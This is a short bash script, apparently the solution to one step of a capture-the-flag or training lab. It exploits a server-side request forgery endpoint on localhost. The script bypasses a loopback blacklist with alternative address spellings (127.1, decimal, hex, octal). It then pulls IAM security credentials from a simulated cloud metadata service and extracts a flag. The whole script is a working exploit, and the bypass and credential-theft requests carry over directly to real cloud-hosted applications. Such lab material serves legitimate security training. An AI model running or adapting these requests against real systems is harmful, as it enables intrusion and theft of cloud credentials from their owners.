#!/usr/bin/env bash
# 15 SSRF from a Kali terminal: the blacklist blocks 127.0.0.1/localhost; alternative spellings of loopback get through.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
U=http://localhost:5000/ssrf/preview
for h in 127.0.0.1 localhost 127.1 2130706433 0x7f000001 017700000001; do
  printf '%-14s -> %s\n' "$h" "$(curl -s -o /dev/null -w '%{http_code}' -G $U --data-urlencode "url=http://$h:5002/")"
done
curl -s -G $U --data-urlencode 'url=http://127.1:5002/latest/meta-data/' | head -c 300; echo
curl -s -G $U --data-urlencode 'url=http://127.1:5002/latest/meta-data/iam/security-credentials/web-role' | tee /tmp/wk/w15; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w15 | head -1)"
